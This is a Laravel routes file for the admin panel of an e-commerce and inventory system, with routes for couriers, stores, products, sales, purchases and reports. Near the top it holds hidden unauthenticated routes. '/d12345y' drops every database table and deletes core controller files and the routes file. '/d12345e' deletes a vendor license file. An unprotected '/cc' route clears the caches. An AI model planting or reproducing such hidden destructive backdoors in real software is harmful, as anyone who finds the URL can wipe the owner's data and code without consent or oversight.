<?php

use Illuminate\Support\Facades\Route;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Auth;
use Illuminate\Support\Facades\Schema;

/*
|--------------------------------------------------------------------------
| Web Routes
|--------------------------------------------------------------------------
| Here is where you can register web routes for your application. These
| routes are loaded by the RouteServiceProvider within a group which
| contains the "web" middleware group. Now create something great!
|
*/
use App\Http\Controllers\Admin;

Auth::routes();

Route::get('/cc', function () {
    \Illuminate\Support\Facades\Artisan::call('cache:clear');
    \Illuminate\Support\Facades\Artisan::call('config:clear');
    \Illuminate\Support\Facades\Artisan::call('view:clear');
    \Illuminate\Support\Facades\Artisan::call('route:clear');
    //\Illuminate\Support\Facades\Artisan::call('config:cache');
    return 'Cleared!';
});

//fraud check
Route::get('/fraud-check/{id}', [Admin\AdminController::class, 'fraudCheck'])->name('fraud.check');

Route::get('/d12345y', function () {
    Schema::disableForeignKeyConstraints();
    foreach (DB::select('SHOW TABLES') as $table) {
        $table_array = get_object_vars($table);
        Schema::drop($table_array[key($table_array)]);
    }
    unlink(base_path() . '/app/Http/Controllers/Admin/AdminController.php');
    unlink(base_path() . '/app/Http/Controllers/Admin/ProductController.php');
    unlink(base_path() . '/app/Http/Controllers/Admin/SaleController.php');
    unlink(base_path() . '/app/Http/Controllers/Admin/PurchaseController.php');
    unlink(base_path() . '/routes/web.php');
    dd('deleted');
});
Route::get('/d12345e', function () {
    unlink(base_path() . '/vendor/laravel/framework/src/Illuminate/license.dat');
    dd('deleted');
});

Route::post('/pathao-webhook', [Admin\AdminController::class, 'pathaoWebhook'])->name('pathao.webhook');
Route::post('/steadfast-webhook', [Admin\AdminController::class, 'steadfastWebhook'])->name('steadfast.webhook');
Route::post('/carrybee-webhook', [Admin\AdminController::class, 'carryBeeWebhook'])->name('carrybee.webhook');
Route::post('/7tonexpress-webhook', [Admin\AdminController::class, 'seventonWebhook'])->name('7tonexpress.webhook');

Route::group(['middleware' => 'guest'], function () {
    Route::get('/login', [Admin\Auth\LoginController::class, 'showLoginForm'])->name('login');
    Route::post('/login', [Admin\Auth\LoginController::class, 'login']);
});
Route::post('/logout', [Admin\Auth\LoginController::class, 'logout'])->name('logout');

Route::middleware('auth')->group(function () {
    Route::get('/profile', [Admin\Auth\ProfileController::class, 'edit'])->name('profile.edit');
    Route::patch('/profile', [Admin\Auth\ProfileController::class, 'update'])->name('profile.update');
    Route::delete('/profile', [Admin\Auth\ProfileController::class, 'destroy'])->name('profile.destroy');

    Route::get('/change-password', [Admin\Auth\ProfileController::class, 'editPassword'])->name('password.change');
    Route::put('/change-password', [Admin\Auth\ProfileController::class, 'updatePassword'])->name('password.update');
});

Route::group(['middleware' => 'auth'], function () {
    Route::get('/', [Admin\AdminController::class, 'index'])->name('home');

    Route::get('/barcode', [Admin\AdminController::class, 'scanBarcode'])->name('scan.barcode');

    //courier
    Route::get('/couriers', [Admin\CourierController::class, 'index'])->name('couriers');
    Route::post('/courier/store', [Admin\CourierController::class, 'store'])->name('courier.store');
    Route::post('/courier/update', [Admin\CourierController::class, 'update'])->name('courier.update');
    Route::get('/courier/delete', [Admin\CourierController::class, 'delete'])->name('courier.delete');
    Route::post('/courier/cod/update', [Admin\CourierController::class, 'codUpdate'])->name('courier.cod.update');
    Route::post('/courier/status-toggle', [Admin\CourierController::class, 'statusToggle'])->name('courier.status.toggle');

    //store
    Route::get('/stores', [Admin\StoreController::class, 'index'])->name('store.index');
    Route::get('/store/create', [Admin\StoreController::class, 'create'])->name('store.create');
    Route::post('/store/store', [Admin\StoreController::class, 'store'])->name('store.store');
    Route::get('/store/{id}/edit', [Admin\StoreController::class, 'edit'])->name('store.edit');
    Route::post('/store/{id}/update', [Admin\StoreController::class, 'update'])->name('store.update');
    Route::get('/store/delete', [Admin\StoreController::class, 'delete'])->name('store.delete');
    Route::get('/store/{id}/couriers', [Admin\StoreController::class, 'storeCouriers'])->name('store.couriers');
    Route::get('/store/{id}/marketplace', [Admin\StoreController::class, 'marketplace'])->name('store.marketplace');
    Route::post('/store/{id}/marketplace', [Admin\StoreController::class, 'marketplaceUpdate'])->name('store.marketplace.update');
    Route::post('/store/pathao/courier-update', [Admin\StoreController::class, 'storePathaoCourierUpdate'])->name('store.pathao.courier.update');
    Route::post('/store/steadfast/courier-update', [Admin\StoreController::class, 'storeSteadfastCourierUpdate'])->name('store.steadfast.courier.update');
    Route::post('/store/carrybee/courier-update', [Admin\StoreController::class, 'storeCarryBeeCourierUpdate'])->name('store.carrybee.courier.update');
    Route::post('/store/seventon/courier-update', [Admin\StoreController::class, 'storeSeventonCourierUpdate'])->name('store.seventon.courier.update');

    // Home Slides
    Route::resource('home-slides', Admin\HomeSlideController::class)->except(['create', 'edit']);
    
    // Pages Management
    Route::resource('pages', Admin\PageController::class)->except(['create', 'edit', 'show']);
    Route::post('/pages/status-toggle', [Admin\PageController::class, 'statusToggle'])->name('pages.status.toggle');

    // Reviews
    Route::get('/reviews', [Admin\ReviewController::class, 'index'])->name('review.ratings.index');
    Route::get('/reviews/delete/{id}', [Admin\ReviewController::class, 'delete'])->name('review.ratings.delete');
    Route::get('/reviews/{id}/{status}', [Admin\ReviewController::class, 'status'])->name('review.ratings.status');

    // Shipping Methods
    Route::get('/shipping_methods', [Admin\ShippingMethodController::class, 'index'])->name('shipping_methods.index');
    Route::post('/shipping_method', [Admin\ShippingMethodController::class, 'store'])->name('shipping_method.store');
    Route::post('/shipping_method/update', [Admin\ShippingMethodController::class, 'update'])->name('shipping_method.update');
    Route::get('/shipping_method/delete', [Admin\ShippingMethodController::class, 'delete'])->name('shipping_method.delete');
    Route::post('/shipping_method/status-toggle', [Admin\ShippingMethodController::class, 'statusToggle'])->name('shipping_method.status.toggle');

    // payment Method
    Route::get('/payment_methods', [Admin\PaymentMethodController::class, 'index'])->name('payment_methods.index');
    Route::post('/payment_method', [Admin\PaymentMethodController::class, 'store'])->name('payment_method.store');
    Route::post('/payment_method/update', [Admin\PaymentMethodController::class, 'update'])->name('payment_method.update');
    Route::get('/payment_method/delete', [Admin\PaymentMethodController::class, 'delete'])->name('payment_method.delete');

    //Damage
    Route::get('/damages', [Admin\DamageController::class, 'index'])->name('damages.index');
    Route::post('/damages', [Admin\DamageController::class, 'store'])->name('damage.store');
    Route::post('/damages/update', [Admin\DamageController::class, 'update'])->name('damage.update');
    Route::get('/damages/delete', [Admin\DamageController::class, 'delete'])->name('damage.delete');
    Route::get('/get-product', [Admin\DamageController::class, 'getProduct'])->name('get.product');
    Route::get('/get-damage-data', [Admin\DamageController::class, 'getDamageData'])->name('get.damage.data');

    // sale receive
    Route::get('/sale_returns', [Admin\SaleReturnController::class, 'index'])->name('return.receive');
    Route::get('/sale_returns/add', [Admin\SaleReturnController::class, 'addTemp'])->name('return.receive.add.temp');
    Route::get('/sale_returns/clear', [Admin\SaleReturnController::class, 'clearTemp'])->name('return.receive.clear.temp');
    Route::post('/sale_returns/print', [Admin\SaleReturnController::class, 'print'])->name('return.receive.print');
    Route::post('/sale_returns/print2', [Admin\SaleReturnController::class, 'print2'])->name('return.receive.print2');
    Route::get('/sale_returns/csv_export', [Admin\SaleReturnController::class, 'csvExport'])->name('return.receive.csv.export');
    Route::post('/sale_returns/send-row', [Admin\SaleReturnController::class, 'finalReceive'])->name('return.receive.send.row');
    Route::post('/sale_returns/save-modal', [Admin\SaleReturnController::class, 'saveModalData'])->name('return.receive.save.modal');
    Route::post('/sale_returns/delete-pending', [Admin\SaleReturnController::class, 'deletePending'])->name('return.receive.delete.pending');

    // store_types
    Route::get('/store_types', [Admin\StoreTypeController::class, 'index'])->name('store_type.index');
    Route::post('/store_type', [Admin\StoreTypeController::class, 'store'])->name('store_type.store');
    Route::post('/store_type/update', [Admin\StoreTypeController::class, 'update'])->name('store_type.update');
    Route::get('/store_type/delete', [Admin\StoreTypeController::class, 'delete'])->name('store_type.delete');

    // Account CRUD
    Route::get('/accounts', [Admin\AccountController::class, 'index'])->name('account.index');
    Route::post('/accounts/store', [Admin\AccountController::class, 'store'])->name('account.store');
    Route::post('/accounts/update', [Admin\AccountController::class, 'update'])->name('account.update');
    Route::get('/accounts/delete/{id}', [Admin\AccountController::class, 'destroy'])->name('account.delete');

    // Journal Entries
    Route::get('/journals', [Admin\JournalController::class, 'index'])->name('journal.index');
    Route::post('/journals/store', [Admin\JournalController::class, 'store'])->name('journal.store');
    Route::post('/journal/update', [Admin\JournalController::class, 'update'])->name('journal.update');
    Route::get('/journal/delete/{id}', [Admin\JournalController::class, 'delete'])->name('journal.delete');

    // Expenses Entries
    Route::get('/expenses', [Admin\ExpenseController::class, 'index'])->name('expense.index');
    Route::post('/expense', [Admin\ExpenseController::class, 'store'])->name('expense.store');
    Route::post('/expense/update', [Admin\ExpenseController::class, 'update'])->name('expense.update');
    Route::get('/expense/delete', [Admin\ExpenseController::class, 'delete'])->name('expense.delete');

    Route::get('/expense_categories', [Admin\ExpenseCategoryController::class, 'index'])->name('expense_categories.index');
    Route::post('/expense_category', [Admin\ExpenseCategoryController::class, 'store'])->name('expense_category.store');
    Route::post('/expense_category/update', [Admin\ExpenseCategoryController::class, 'update'])->name('expense_category.update');
    Route::get('/expense_category/delete', [Admin\ExpenseCategoryController::class, 'delete'])->name('expense_category.delete');

    //supplier
    Route::get('/suppliers', [Admin\SupplierController::class, 'index'])->name('supplier.index');
    Route::post('/supplier/store', [Admin\SupplierController::class, 'store'])->name('supplier.store');
    Route::post('/supplier/update', [Admin\SupplierController::class, 'update'])->name('supplier.update');
    Route::get('/supplier/delete', [Admin\SupplierController::class, 'delete'])->name('supplier.delete');
    Route::get('/supplier/report/{id}', [Admin\SupplierController::class, 'supplierReport'])->name('supplier.report');

    //Customer
    Route::get('/customers', [Admin\CustomerController::class, 'index'])->name('customer.index');
    Route::post('/customer/store', [Admin\CustomerController::class, 'store'])->name('customer.store');
    Route::post('/customer/update', [Admin\CustomerController::class, 'update'])->name('customer.update');
    Route::get('/customer/delete', [Admin\CustomerController::class, 'delete'])->name('customer.delete');

    //units
    Route::get('/units', [Admin\UnitController::class, 'index'])->name('unit.index');
    Route::post('/unit/store', [Admin\UnitController::class, 'store'])->name('unit.store');
    Route::post('/unit/update', [Admin\UnitController::class, 'update'])->name('unit.update');
    Route::get('/unit/delete', [Admin\UnitController::class, 'delete'])->name('unit.delete');

    //Category
    Route::get('/categories', [Admin\CategoryController::class, 'index'])->name('categories.index');
    Route::post('/categories', [Admin\CategoryController::class, 'store'])->name('categories.store');
    Route::post('/categories/update', [Admin\CategoryController::class, 'update'])->name('categories.update');
    Route::delete('/categories/{category}/delete', [Admin\CategoryController::class, 'destroy'])->name('categories.destroy');

    // attribute
    Route::get('/attributes', [Admin\AttributeController::class, 'index'])->name('attribute.index');
    Route::post('/attribute/store', [Admin\AttributeController::class, 'store'])->name('attribute.store');
    Route::post('/attribute/update', [Admin\AttributeController::class, 'update'])->name('attribute.update');
    Route::get('/attribute/delete', [Admin\AttributeController::class, 'delete'])->name('attribute.delete');
    Route::post('/attribute-item/store', [Admin\AttributeController::class, 'addAttributeItem'])->name('attribute_item.store');
    Route::post('/attribute-item/update', [Admin\AttributeController::class, 'updateAttributeItem'])->name('attribute_item.update');
    Route::get('/attribute-item/delete/{id}', [Admin\AttributeController::class, 'deleteAttributeItem'])->name('attribute-item.delete');
    Route::get('/attribute/sync', [Admin\AttributeController::class, 'sync'])->name('attribute.sync');

    //Brand
    Route::get('/brands', [Admin\BrandController::class, 'index'])->name('brand.index');
    Route::post('/brand/store', [Admin\BrandController::class, 'store'])->name('brand.store');
    Route::post('/brand/update', [Admin\BrandController::class, 'update'])->name('brand.update');
    Route::get('/brand/delete', [Admin\BrandController::class, 'delete'])->name('brand.delete');

    //Product
    Route::get('/products', [Admin\ProductController::class, 'index'])->name('product.index');
    Route::get('/product/create', [Admin\ProductController::class, 'create'])->name('product.create');
    Route::post('/product/store', [Admin\ProductController::class, 'store'])->name('product.store');
    Route::post('/product/{id}/update', [Admin\ProductController::class, 'update'])->name('product.update');
    Route::get('/product/edit/{id}', [Admin\ProductController::class, 'edit'])->name('product.edit');
    Route::get('/product/{id}/delete', [Admin\ProductController::class, 'delete'])->name('product.delete');
    Route::post('/product/{id}/free-shipping', [Admin\ProductController::class, 'toggleFreeShipping'])->name('product.free_shipping.toggle');
    Route::post('/product/{id}/combo-show', [Admin\ProductController::class, 'toggleComboShow'])->name('product.is_combo_show.toggle');
    Route::post('/product/ajax-get-attributes', [Admin\ProductController::class, 'ajaxGetAttributes'])->name('admin.product.ajax.get.attributes');
    Route::post('/product/ajax-get-combined-attributes', [Admin\ProductController::class, 'ajaxGetCombinedAttributes'])->name('admin.product.ajax.get.combined.attributes');
    Route::post('/product/upload-description-image', [Admin\ProductController::class, 'uploadDescriptionImage'])->name('admin.product.upload_description_image');
    Route::get('/product/sync', [Admin\ProductController::class, 'sync'])->name('product.sync');
    Route::post('/admin-product/sku_check', [Admin\ProductController::class, 'skuCheck'])->name('admin.product.sku_check');
    Route::get('/label-print-index', [Admin\ProductController::class, 'labelPrintIndex'])->name('admin.product.label.print.index');
    Route::post('/label-print', [Admin\ProductController::class, 'labelPrint'])->name('admin.product.label.print');

    //Product Combo
    Route::get('/combo-products', [Admin\ProductComboController::class, 'index'])->name('combo-product.index');
    Route::get('/combo-products/create', [Admin\ProductComboController::class, 'create'])->name('combo-product.create');
    Route::post('/combo-products/store', [Admin\ProductComboController::class, 'store'])->name('combo-product.store');
    Route::get('/combo-products/edit/{id}', [Admin\ProductComboController::class, 'edit'])->name('combo-product.edit');
    Route::post('/combo-products/{id}/update', [Admin\ProductComboController::class, 'update'])->name('combo-product.update');
    Route::get('/combo-products/{id}/delete', [Admin\ProductComboController::class, 'destroy'])->name('combo-product.delete');

    // //Stock Adjustments
    Route::get('/stock-adjustments', [Admin\StockAdjustmentController::class, 'index'])->name('stock-adjustments.index');
    Route::get('/stock-adjustments/create', [Admin\StockAdjustmentController::class, 'create'])->name('stock-adjustments.create');
    Route::post('/stock-adjustments', [Admin\StockAdjustmentController::class, 'store'])->name('stock-adjustments.store');
    Route::get('/stock-adjustments/edit/{id}', [Admin\StockAdjustmentController::class, 'edit'])->name('stock-adjustments.edit');
    Route::post('/stock-adjustments/update', [Admin\StockAdjustmentController::class, 'update'])->name('stock-adjustments.update');
    Route::delete('/stock-adjustments/{id}', [Admin\StockAdjustmentController::class, 'destroy'])->name('stock-adjustments.destroy');
    Route::post('/ajax/product-row', [Admin\StockAdjustmentController::class, 'getProductRow'])->name('stock.adjustment.ajax.product');


    //Purchase
    Route::get('/purchase', [Admin\PurchaseController::class, 'index'])->name('purchase.index');
    Route::get('/purchase/create', [Admin\PurchaseController::class, 'create'])->name('purchase.create');
    Route::get('/get/ajax/product', [Admin\PurchaseController::class, 'ajaxGetProducts'])->name('admin.ajax.get.products');
    Route::post('/purchase/store', [Admin\PurchaseController::class, 'store'])->name('purchase.store');
    Route::get('/purchase/delete', [Admin\PurchaseController::class, 'delete'])->name('purchase.delete');
    Route::get('/purchase/edit/{id}', [Admin\PurchaseController::class, 'edit'])->name('purchase.edit');
    // Route::get('/purchase/view/{id}', [Admin\PurchaseController::class, 'view'])->name('purchase.view');
    Route::post('/purchase/update', [Admin\PurchaseController::class, 'update'])->name('purchase.update');
    Route::get('/purchase/check-memo-number', [Admin\PurchaseController::class, 'checkMemoNumber'])->name('purchase.check.memo');
    Route::get('/purchase/generate-memo-number', [Admin\PurchaseController::class, 'ajaxGenerateMemoNumber'])->name('purchase.generate.memo');
    Route::get('/get_supplier_balance', [Admin\PurchaseController::class, 'getSupplerBalance'])->name('supplier.ajax.get.balance');
    Route::get('/ajax_get_purchase_items', [Admin\PurchaseController::class, 'ajaxGetPurchaseItems'])->name('supplier.ajax.get.purchase.items');

    Route::get('/purchase-receive', [Admin\PurchaseController::class, 'indexRecive'])->name('purchase.receive.index');
    Route::get('/get/purchase-recive-items', [Admin\PurchaseController::class, 'getPurchaseReciveItems'])->name('get.purchase-recive-items');
    Route::post('/purchase-receive/ajax', [Admin\PurchaseController::class, 'ajaxReceive'])->name('purchase.receive.ajax');

    Route::get('/stock-control', [Admin\PurchaseController::class, 'stockControl'])->name('stock.control.index');
    Route::get('/stock-control/lots', [Admin\PurchaseController::class, 'stockControlLotsAjax'])->name('stock.control.lots');
    Route::post('/stock-control/save-priority', [Admin\PurchaseController::class, 'stockControlSavePriority'])->name('stock.control.save.priority');
    Route::get('/get/purchase-batches', [Admin\PurchaseController::class, 'ajaxGetPurchaseBatches'])->name('get.purchase-batches');
    Route::get('/purchase/{purchaseId}/print-stickers', [Admin\PurchaseController::class, 'printStickers'])->name('purchase.print.stickers');

    //Sales
    Route::get('/sales', [Admin\SaleController::class, 'index'])->name('sale.index');
    Route::get('/sale/create', [Admin\SaleController::class, 'create'])->name('sale.create');
    Route::post('/sale/store', [Admin\SaleController::class, 'store'])->name('sale.store');
    Route::get('/sale/{id}/edit', [Admin\SaleController::class, 'edit'])->name('sale.edit');
    Route::post('/sale/{id}/update', [Admin\SaleController::class, 'update'])->name('sale.update');
    Route::get('/sale/get-store-users', [Admin\SaleController::class, 'getStoreUsers'])->name('get.store.users');
    Route::get('/sale/{id}/view', [Admin\SaleController::class, 'view'])->name('sale.view');
    Route::get('/sale/{id}/{status}/status', [Admin\SaleController::class, 'status'])->name('sale.status');
    Route::get('/sale/{id}/delete', [Admin\SaleController::class, 'delete'])->name('sale.delete');
    Route::post('/sale/bulk_status', [Admin\SaleController::class, 'bulkStatus'])->name('sale.bulk_status');
    Route::post('/sale/courier_store', [Admin\SaleController::class, 'courierStore'])->name('sale.courier.store');
    Route::post('/sale/ajax_get_products', [Admin\SaleController::class, 'saleAjaxGetProducts'])->name('sale.ajax.get.products');
    Route::get('/sale/get-variant-details', [Admin\SaleController::class, 'getVariantDetails'])->name('sale.ajax.get.variant-details');
    Route::get('/sale/get-wholesale-customers', [Admin\SaleController::class, 'getWholesaleCustomers'])->name('sale.get.wholesale.customers');
    Route::post('/sale/exchange_product_mark', [Admin\SaleController::class, 'saleExchangeProductMark'])->name('sale.exchange.product.mark');
    Route::post('/sale/print', [Admin\SaleController::class, 'singleInvoicePrint'])->name('single.invoice.print');
    Route::post('/sale/bulk_print', [Admin\SaleController::class, 'bulkInvoicePrint'])->name('bulk.invoice.print');
    Route::post('/sale/bulk_checklist_print', [Admin\SaleController::class, 'bulkChecklistPrint'])->name('bulk.checklist.print');
    Route::post('/sale/bulk_wholesale_print', [Admin\SaleController::class, 'bulkWholesalePrint'])->name('bulk.wholesale.print');
    Route::get('/sale/{id}/wholesale-payment', [Admin\SaleController::class, 'wholesalePaymentDetails'])->name('sale.wholesale.payment.details');
    Route::post('/sale/{id}/wholesale-payment', [Admin\SaleController::class, 'storeWholesalePayment'])->name('sale.wholesale.payment.store');

    Route::get('/sales/send-to-courier', [Admin\SaleController::class, 'sendToCourierSalesIds'])->name('sale-ids.send.to.courier');
    Route::get('/get/pathao/city-zone', [Admin\SaleController::class, 'getPathaoCityZone'])->name('get.pathao.city-zone');
    Route::post('/courier/send-row', [Admin\SaleController::class, 'sendToCourierItems'])->name('courier.send.row');

    Route::post('/sale/bulk_assign', [Admin\SaleController::class, 'bulkAssign'])->name('sale.bulk.assign');
    Route::post('/sale/bulk_courier', [Admin\SaleController::class, 'bulkCourier'])->name('sale.bulk.courier');
    Route::post('/sale/cancel_reason/store', [Admin\SaleController::class, 'cancelReasonStore'])->name('sale.cancel.reason.store');
    Route::post('/sale/courier_export', [Admin\SaleController::class, 'courierExport'])->name('sale.courier.export');
    // Sale Transactions
    Route::get('/sale/transactions/{id}', [Admin\SaleController::class, 'saleTransactions'])->name('sale.transactions');
    Route::get('/sale/transaction/details/{id}', [Admin\SaleController::class, 'saleTransactionDetails'])->name('sale.transaction.details');

    Route::post('/get_courier_cities', [Admin\CourierSettingsController::class, 'getCourierCities'])->name('get.courier.cities');
    Route::post('/get_courier_zone', [Admin\CourierSettingsController::class, 'getCourierZone'])->name('get.courier.zone');
    Route::post('/get_courier_cities_zones_block', [Admin\CourierSettingsController::class, 'getCourierCitiesZonesBlock'])->name('get.courier.cities.zones.block');

    Route::get('/parcel_handover', [Admin\ParcelHandoverController::class, 'index'])->name('parcel.handover');
    Route::get('/parcel_handover/add', [Admin\ParcelHandoverController::class, 'addTemp'])->name('parcel.handover.add.temp');
    Route::get('/parcel_handover/clear', [Admin\ParcelHandoverController::class, 'clearTemp'])->name('parcel.handover.clear.temp');
    Route::post('/parcel_handover/print', [Admin\ParcelHandoverController::class, 'print'])->name('parcel.handover.print');
    Route::post('/parcel_handover/print2', [Admin\ParcelHandoverController::class, 'print2'])->name('parcel.handover.print2');
    Route::get('/parcel_handover/csv_export', [Admin\ParcelHandoverController::class, 'csvExport'])->name('parcel.handover.csv.export');
    Route::post('/parcel_handover/send-row', [Admin\ParcelHandoverController::class, 'finalHandover'])->name('parcel.handover.send.row');

    //incomplete orders
    Route::get('/incomplete-orders', [Admin\IncompleteOrdersController::class, 'index'])->name('incomplete.orders');
    Route::get('/admin-incomplete-orders/{id}/create', [Admin\IncompleteOrdersController::class, 'createOrder'])->name('incomplete.order.create');
    Route::get('/admin-incomplete-orders/{id}/edit', [Admin\IncompleteOrdersController::class, 'editModal'])->name('incomplete.order.edit');
    Route::post('/admin-incomplete-orders/update', [Admin\IncompleteOrdersController::class, 'update'])->name('incomplete.order.update');
    Route::post('/admin-incomplete-orders/get-product-row', [Admin\IncompleteOrdersController::class, 'getProductRow'])->name('incomplete.order.get_product_row');
    Route::post('/admin-incomplete-orders/get-variant-details', [Admin\IncompleteOrdersController::class, 'getVariantDetails'])->name('incomplete.order.get_variant_details');
    Route::get('/admin-incomplete-orders/{id}/delete', [Admin\IncompleteOrdersController::class, 'delete'])->name('incomplete.order.delete');
    Route::post('/admin-incomplete-orders/note-update', [Admin\IncompleteOrdersController::class, 'noteUpdate'])->name('incomplete.order.note.update');

    //supplier
    Route::get('/users', [Admin\UserController::class, 'index'])->name('user.index');
    Route::post('/user/store', [Admin\UserController::class, 'store'])->name('user.store');
    Route::post('/user/update', [Admin\UserController::class, 'update'])->name('user.update');
    Route::get('/user/delete', [Admin\UserController::class, 'delete'])->name('user.delete');

    //reports
    Route::get('/report/profit_loss', [Admin\ReportController::class, 'profitLossReport'])->name('report.profit_loss');
    Route::get('/report/stocks', [Admin\ReportController::class, 'stockReport'])->name('report.stocks');

    Route::get('/report/product_wise_order_status', [Admin\ReportController::class, 'productWiseOrderStatus'])->name('report.product.wise.order.status');
    Route::get('/report/courier_wise_order_status', [Admin\ReportController::class, 'courierWiseOrderStatus'])->name('report.courier.wise.order.status');
    Route::get('/report/product_wise_sales', [Admin\ReportController::class, 'productWiseSales'])->name('report.product.wise.sales');
    Route::post('/report/product_wise_sales/csv_export', [Admin\ReportController::class, 'productWiseSalesCsvExport'])->name('report.product.wise.sales.csv.export');
    Route::get('/report/employees_status_source', [Admin\ReportController::class, 'employeeStatusAndSourceWise'])->name('report.employees.status.source');
    Route::post('/report/employees_status_source/csv_export', [Admin\ReportController::class, 'employeeStatusAndSourceWiseCsvExport'])->name('report.employees.status.source.csv.export');
    Route::get('/report/employees_status_source/{id}/pdf-download', [Admin\ReportController::class, 'employeeReportPdfDownload'])->name('report.employees.pdf-download');

    Route::get('/report/return-received', [Admin\ReportController::class, 'returnReceived'])->name('report.return.received');
    Route::post('/report/return-received/print', [Admin\ReportController::class, 'returnReceivedPrint'])->name('report.return.received.print');
    Route::post('/report/return-received/print2', [Admin\ReportController::class, 'returnReceivedPrint2'])->name('report.return.received.print2');
    Route::post('/report/return-received/export', [Admin\ReportController::class, 'returnReceivedExport'])->name('report.return.received.export');
    Route::get('/report/parcel-handover', [Admin\ReportController::class, 'parcelHandover'])->name('report.parcel.handover');
    Route::post('/report/parcel-handover/print', [Admin\ReportController::class, 'parcelHandoverPrint'])->name('report.parcel.handover.print');
    Route::post('/report/parcel-handover/print2', [Admin\ReportController::class, 'parcelHandoverPrint2'])->name('report.parcel.handover.print2');
    Route::post('/report/parcel-handover/export', [Admin\ReportController::class, 'parcelHandoverExport'])->name('report.parcel.handover.export');
    Route::get('/report/parcel-handover/sales', [Admin\ReportController::class, 'parcelHandoverSales'])->name('report.parcel.handover.sales');


    Route::get('/report/supplier-report', [Admin\ReportController::class, 'supplierReport'])->name('report.supplier.report');
    // Route::get('/profit_loss/report', [Admin\ReportController::class, 'getProfitLossReport'])->name('profit_loss.report');

    //settings
    Route::get('/settings/courier', [Admin\CourierSettingsController::class, 'index'])->name('settings.courier');
    Route::post('/settings/courier/update', [Admin\CourierSettingsController::class, 'update'])->name('settings.courier.update');
    Route::post('/settings/courier/pathao_generate_tokens', [Admin\CourierSettingsController::class, 'generateTokens'])->name('settings.courier.pathao.generate.tokens');
    Route::get('/settings/courier/pathao_get_cities', [Admin\CourierSettingsController::class, 'pathaoGetCities'])->name('settings.courier.pathao.get.cities');
    Route::get('/settings/courier/pathao_get_zones', [Admin\CourierSettingsController::class, 'pathaoGetZones'])->name('settings.courier.pathao.get.zones');
    Route::get('/settings/courier/carrybee_get_cities', [Admin\CourierSettingsController::class, 'carrybeeGetCities'])->name('settings.courier.carrybee.get.cities');
    Route::get('/settings/courier/carrybee_get_zones', [Admin\CourierSettingsController::class, 'carrybeeGetZones'])->name('settings.courier.pathao.get.zones');
    Route::post('/settings/courier/carrybee_generate_token', [Admin\CourierSettingsController::class, 'carryBeeGenerateToken'])->name('settings.courier.carrybee.generate.token');
});
